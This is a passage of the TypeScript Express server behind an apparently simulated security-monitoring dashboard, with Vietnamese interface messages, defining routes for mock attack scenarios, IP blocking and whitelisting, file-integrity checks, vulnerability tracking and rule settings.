        endpoint: '/api/v1/catalog/search',
        payload: `burst_rate=${burst} req/10s · syn_flood=false · ua=curl/8.5`,
        forcedType: 'DDoS',
        burstCount: burst,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'fim_tamper') {
      const fimRule = state.rules.find((r) => r.id === 'RULE-FIM-01');
      const targetFile =
        state.fimFiles.find((f) => f.status === 'Verified') || state.fimFiles[0];
      targetFile.currentSha256 = sha256(`tampered-${Date.now()}-${targetFile.path}`);
      targetFile.status = 'Modified';
      targetFile.lastChecked = new Date().toISOString();
      targetFile.changedBy = 'uid=33 (unauthorized-shell)';

      const existingEventIds = new Set(state.events.map((e) => e.id));
      const fimEvent: AttackEvent = {
        id: generateUniqueId('EVT', existingEventIds),
        timestamp: new Date().toISOString(),
        sourceIp: '10.0.4.15',
        origin: 'Host nội bộ · app-node-01',
        method: 'FS_WRITE',
        endpoint: targetFile.path,
        attackType: 'FIM',
        severity: fimRule?.severity || 'Critical',
        ruleId: fimRule?.id || 'RULE-FIM-01',
        ruleName: fimRule?.name || 'Sai lệch mã băm SHA-256 tệp nhạy cảm',
        payload: `baseline=${targetFile.baselineSha256.slice(0, 16)}... != current=${targetFile.currentSha256.slice(0, 16)}...`,
        matchedPattern: 'SHA256_MISMATCH',
        status: 'Logged',
        autoBlocked: false,
      };
      state.events.unshift(fimEvent);
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({ ok: true, scenario, event: fimEvent, snapshot: computeSnapshot() });
      return;
    }

    res.status(400).json({ error: 'Kịch bản mô phỏng không hợp lệ.' });
  });

  app.patch('/api/events/:id', (req: Request, res: Response) => {
    const { id } = req.params;
    const { action } = req.body as { action?: 'acknowledge' | 'block_ip' };
    const event = state.events.find((e) => e.id === id);
    if (!event) {
      res.status(404).json({ error: 'Không tìm thấy sự kiện.' });
      return;
    }

    if (action === 'acknowledge') {
      event.status = 'Acknowledged';
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({ ok: true, event, snapshot: computeSnapshot() });
      return;
    }

    if (action === 'block_ip') {
      const result = applyBlockIp({
        ip: event.sourceIp,
        reason: `Chặn từ sự kiện ${event.id}: ${event.attackType}`,
        triggerType: 'Manual',
        attackType: event.attackType,
        layer: event.attackType === 'DDoS' ? 'Firewall iptables' : 'WAF Nginx',
        ttlMinutes: 60,
      });
      if (result.blocked) {
        event.status = 'Blocked';
        event.autoBlocked = true;
      }
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({
        ok: result.blocked,
        message: result.skippedReason,
        event,
        snapshot: computeSnapshot(),
      });
      return;
    }

    res.status(400).json({ error: 'Hành động không hợp lệ.' });
  });

  app.post('/api/firewall/block', (req: Request, res: Response) => {
    const { ip, reason, layer, ttlMinutes } = req.body as {
      ip?: string;
      reason?: string;
      layer?: EnforcementLayer;
      ttlMinutes?: number;
    };
    const trimmedIp = (ip || '').trim();
    if (!trimmedIp || net.isIP(trimmedIp) === 0) {
      res.status(400).json({ error: 'Địa chỉ IP không đúng định dạng IPv4 hoặc IPv6.' });
      return;
    }
    const result = applyBlockIp({
      ip: trimmedIp,
      reason: (reason || '').trim() || 'Chặn thủ công bởi quản trị viên SOC',
      triggerType: 'Manual',
      attackType: 'Policy',
      layer: layer || 'WAF Nginx',
      ttlMinutes: Number.isFinite(ttlMinutes) ? Number(ttlMinutes) : 60,
    });
    if (!result.blocked) {
      res.status(409).json({ error: result.skippedReason });
      return;
    }
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, entry: result.entry, snapshot: computeSnapshot() });
  });

  app.delete('/api/firewall/block/:ip', (req: Request, res: Response) => {
    let targetIp = '';
    try {
      targetIp = decodeURIComponent(req.params.ip);
    } catch {
      res.status(400).json({ error: 'Tham số IP không hợp lệ.' });
      return;
    }
    state.blockedIps = state.blockedIps.filter((item) => item.ip !== targetIp);
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, snapshot: computeSnapshot() });
  });

  app.post('/api/firewall/whitelist', (req: Request, res: Response) => {
    const { ip, label } = req.body as { ip?: string; label?: string };
    const trimmedIp = (ip || '').trim();
    if (!trimmedIp || net.isIP(trimmedIp) === 0) {
      res.status(400).json({ error: 'Địa chỉ IP không đúng định dạng IPv4 hoặc IPv6.' });
      return;
    }
    if (!state.whitelist.some((w) => w.ip === trimmedIp)) {
      state.whitelist.unshift({
        ip: trimmedIp,
        label: (label || '').trim() || 'IP tin cậy',
        addedAt: new Date().toISOString(),
      });
    }
    state.blockedIps = state.blockedIps.filter((b) => b.ip !== trimmedIp);
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, snapshot: computeSnapshot() });
  });

  app.delete('/api/firewall/whitelist/:ip', (req: Request, res: Response) => {
    let targetIp = '';
    try {
      targetIp = decodeURIComponent(req.params.ip);
    } catch {
      res.status(400).json({ error: 'Tham số IP không hợp lệ.' });
      return;
    }
    state.whitelist = state.whitelist.filter((w) => w.ip !== targetIp);
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, snapshot: computeSnapshot() });
  });

  app.post('/api/fim', (req: Request, res: Response) => {
    const { path: filePath, service } = req.body as { path?: string; service?: string };
    const cleanPath = (filePath || '').trim();
    if (!cleanPath) {
      res.status(400).json({ error: 'Vui lòng nhập đường dẫn tệp cần giám sát.' });
      return;
    }
    if (state.fimFiles.some((f) => f.path === cleanPath)) {
      res.status(409).json({ error: 'Đường dẫn tệp này đã có trong danh sách giám sát FIM.' });
      return;
    }
    const hash = sha256(`baseline-${cleanPath}-${Date.now()}`);
    const entry: FimFileEntry = {
      id: generateUniqueId('FIM', new Set(state.fimFiles.map((f) => f.id))),
      path: cleanPath,
      service: (service || '').trim() || 'Watched App Service',
      baselineSha256: hash,
      currentSha256: hash,
      lastChecked: new Date().toISOString(),
      status: 'Verified',
    };
    state.fimFiles.push(entry);
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, file: entry, snapshot: computeSnapshot() });
  });

  app.post('/api/fim/scan', (_req: Request, res: Response) => {
    const now = new Date().toISOString();
    for (const file of state.fimFiles) {
      file.lastChecked = now;
    }
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, checkedCount: state.fimFiles.length, snapshot: computeSnapshot() });
  });

  app.post('/api/fim/:id/restore', (req: Request, res: Response) => {
    const file = state.fimFiles.find((f) => f.id === req.params.id);
    if (!file) {
      res.status(404).json({ error: 'Không tìm thấy tệp FIM.' });
      return;
    }
    const { mode } = req.body as { mode?: 'restore_baseline' | 'accept_new_baseline' };
    if (mode === 'accept_new_baseline') {
      file.baselineSha256 = file.currentSha256;
    } else {
      file.currentSha256 = file.baselineSha256;
    }
    file.status = 'Verified';
    file.changedBy = undefined;
    file.lastChecked = new Date().toISOString();
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, file, snapshot: computeSnapshot() });
  });

  app.post('/api/vulns/scan', (_req: Request, res: Response) => {
    const now = new Date().toISOString();
    const extraId = 'CVE-2024-47874';
    let addedCount = 0;
    if (!state.vulns.some((v) => v.cveId === extraId)) {
      state.vulns.unshift({
        id: generateUniqueId('VULN', new Set(state.vulns.map((v) => v.id))),
        cveId: extraId,
        title: 'Starlette < 0.40.0 có nguy cơ cạn kiệt bộ nhớ khi phân tích multipart form lớn',
        component: 'starlette==0.38.6 (fastapi dependency)',
        cvss: 8.7,
        severity: 'High',
        remediation: 'Nâng cấp fastapi>=0.115.6 và starlette>=0.40.0 trong requirements.txt.',
        status: 'Open',
        detectedAt: now,
      });
      addedCount = 1;
    }
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, addedCount, total: state.vulns.length, snapshot: computeSnapshot() });
  });

  app.patch('/api/vulns/:id', (req: Request, res: Response) => {
    const vuln = state.vulns.find((v) => v.id === req.params.id);
    if (!vuln) {
      res.status(404).json({ error: 'Không tìm thấy lỗ hổng.' });
      return;
    }
    vuln.status = vuln.status === 'Open' ? 'Mitigated' : 'Open';
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, vuln, snapshot: computeSnapshot() });
  });

  app.patch('/api/rules/:id', (req: Request, res: Response) => {
    const rule = state.rules.find((r) => r.id === req.params.id);
    if (!rule) {
      res.status(404).json({ error: 'Không tìm thấy quy tắc.' });
      return;
    }
    const { enabled, autoBlock, thresholdValue, blockTtlMinutes } = req.body as {
      enabled?: boolean;
      autoBlock?: boolean;
      thresholdValue?: number;
      blockTtlMinutes?: number;
    };
    if (typeof enabled === 'boolean') rule.enabled = enabled;
    if (typeof autoBlock === 'boolean') rule.autoBlock = autoBlock;
    if (typeof thresholdValue === 'number' && Number.isFinite(thresholdValue) && thresholdValue >= 1 && thresholdValue <= 10000) {
      rule.thresholdValue = Math.round(thresholdValue);
      if (rule.attackType === 'Brute-force') {
        rule.thresholdText = `> ${rule.thresholdValue} lần thất bại / ${rule.windowSeconds} giây`;
      } else if (rule.attackType === 'DDoS') {
        rule.thresholdText = `> ${rule.thresholdValue} request / ${rule.windowSeconds} giây`;
      }
    }
    if (typeof blockTtlMinutes === 'number' && Number.isFinite(blockTtlMinutes) && blockTtlMinutes >= 0 && blockTtlMinutes <= 525600) {
      rule.blockTtlMinutes = Math.round(blockTtlMinutes);
    }
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, rule, snapshot: computeSnapshot() });
  });

  app.patch('/api/roadmap/:taskId', (req: Request, res: Response) => {
    const task = state.roadmap.find((t) => t.id === req.params.taskId);
    if (!task) {
      res.status(404).json({ error: 'Không tìm thấy hạng mục lộ trình.' });
      return;
    }
    task.completed = !task.completed;
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, task, snapshot: computeSnapshot() });
  });

  app.post('/api/reset', (_req: Request, res: Response) => {
    const fresh = createInitialState();
    state.events = fresh.events;
    state.blockedIps = fresh.blockedIps;
    state.whitelist = fresh.whitelist;
    state.fimFiles = fresh.fimFiles;
    state.vulns = fresh.vulns;
    state.rules = fresh.rules;
    state.trafficSeries = fresh.trafficSeries;
    state.roadmap = fresh.roadmap;
    slidingWindows.clear();
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, snapshot: computeSnapshot() });
  });

  if (process.env.NODE_ENV !== 'production') {
    const { createServer: createViteServer } = await import('vite');
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: 'spa',
    });
    app.use(vite.middlewares);
  } else {
    const distDir = path.resolve(process.cwd(), 'dist');
    app.use(express.static(distDir));
    app.get('*', (_req: Request, res: Response) => {
      res.sendFile(path.join(distDir, 'index.html'));
    });
  }

  app.listen(PORT, '0.0.0.0', () => {
    console.log(`AppSec Sentinel server listening on http://0.0.0.0:${PORT}`);
  });
}

startServer();
